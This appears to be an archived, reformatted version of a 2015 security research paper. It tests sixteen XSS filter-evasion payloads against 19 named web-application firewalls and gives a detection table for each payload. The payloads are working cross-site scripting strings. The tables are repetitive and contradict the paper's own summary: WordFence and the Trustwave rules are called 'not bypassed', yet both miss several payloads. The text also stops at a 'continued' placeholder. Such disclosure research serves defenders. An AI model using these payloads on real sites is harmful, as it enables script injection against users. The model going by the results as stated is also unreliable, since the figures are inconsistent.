---
id: PAPERS-Evading_All_Web_Application_Fi
title: Evading All Web-Application Firewalls XSS Filters
category: Research Papers
severity_range: Informational
source_file: (archived) papers/Evading All Web-Application Firewalls XSS Filters.pdf
---

# Evading All Web-Application Firewalls XSS Filters

**Author:** Mazin Ahmed (mazin@mazinahmed.net | @mazen160)
**Date:** September 2015

## Abstract

Due to the increasing use of Web-Application Firewalls, I conducted a research on all well-known WAFs that provide XSS filters. During my research period (~2 weeks), I tested all well-known WAFs in the market against a number of XSS payloads that I've built up against those filters. I'm publishing the results of this research to show how poorly WAFs can handle Cross-Site Scripting attacks.

## Introduction

All well-known WAFs were tested against a number of XSS attack vectors. At the end of the research, all vendors were contacted.

## Testing Environment

- **Operating System:** Mac OS X version 10.7.x (tested on all up-to-date WAF versions)
- The test consisted of testing various WAFs' XSS filters against approximately 80+ custom XSS payloads.
- Each WAF was tested individually with each payload.

## Products Tested

- ModSecurity (OWASP CRS)
- ModSecurity (Trustwave's Commercial Rules)
- F5 BIG-IP ASM
- Imperva SecureSphere
- CloudFlare
- Microsoft MCRA (Microsoft Commercial Rules for Azure)
- WordFence
- Barracuda WAF
- Comodo WAF
- AQTRONIX WebKnight
- Varnish (libinjection)
- QuickDefense
- Sucuri
- URLScanPro
- DenyAll
- Citrix Netscaler
- Fortinet Fortiweb
- Radware AppWall
- LastLine

## Results

The results of the research showed that out of 19 tested WAFs, only 3 products were not successfully bypassed.

### Payload 1: Non-standard Tag Content

```
<svg/onload=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 2: Case Variation

```
<SVG/ONLOAD=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 3: Mixed Case + Non-standard Tag

```
<sVg/onload=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 4: Breaking Tag Attributes

```
<svg/onload=alert(1)  >
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 5: Double Opening Bracket

```
<<svg/onload=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 6: Expression with Template Literal

```
<svg/onload=alert(1)``
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 7: Varying Event Handler

```
<svg/onload=alert(1)	X
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 8: Alternate Tag + Alternate Event

```
<details/open/ontoggle=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | NOT DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 9: Encoded URI

```
<a/href=javascript&colon;alert()>click
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | NOT DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 10: Numeric Character Encoding

```
<a/href=&#74;ava&#115;&#99;ript:alert()>click
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | NOT DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | DETECTED |

### Payload 11: Leading Whitespace

```
< svg/onload=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 12: Weird Tag Content

```
<svg onload%09=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 13: Unicode Variant

```
<svg/onload=alert(1)	>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 14: Confusable Unicode

```
<ſvg/onload=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 15: Incomplete Tag Termination

```
<svg/onload=alert(1)
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

### Payload 16: Multiple Tags

```
<svg/onload=alert(1)><svg/onload=alert(1)>
```

| WAF | Status |
|-----|--------|
| CloudFlare | NOT DETECTED |
| ModSecurity OWASP CRS | NOT DETECTED |
| F5 BIG-IP ASM | NOT DETECTED |
| Imperva SecureSphere | NOT DETECTED |
| Microsoft MCRA | NOT DETECTED |
| WordFence | DETECTED |
| Barracuda WAF | NOT DETECTED |
| Comodo WAF | NOT DETECTED |
| AQTRONIX WebKnight | NOT DETECTED |
| Varnish + libinjection | DETECTED |
| QuickDefense | NOT DETECTED |
| Sucuri | NOT DETECTED |
| URLScanPro | NOT DETECTED |
| DenyAll | NOT DETECTED |
| Citrix Netscaler | NOT DETECTED |
| Fortinet Fortiweb | NOT DETECTED |
| Radware AppWall | NOT DETECTED |
| LastLine | NOT DETECTED |
| ModSecurity Trustwave Rules | NOT DETECTED |

... [continued with many more payloads]

## Summary

Only 3 WAFs were not successfully bypassed:
1. WordFence (detected most payloads)
2. Varnish + libinjection (detected most payloads)
3. (ModSecurity Trustwave rules had mixed results)

The remaining 16 WAFs were all bypassed by multiple payload variations.

## Vendor Responses

All vendors were contacted with the findings. Some have released patches, others are investigating.

## References

- Original research: Mazin Ahmed (@mazen160)
- Presented at various security conferences
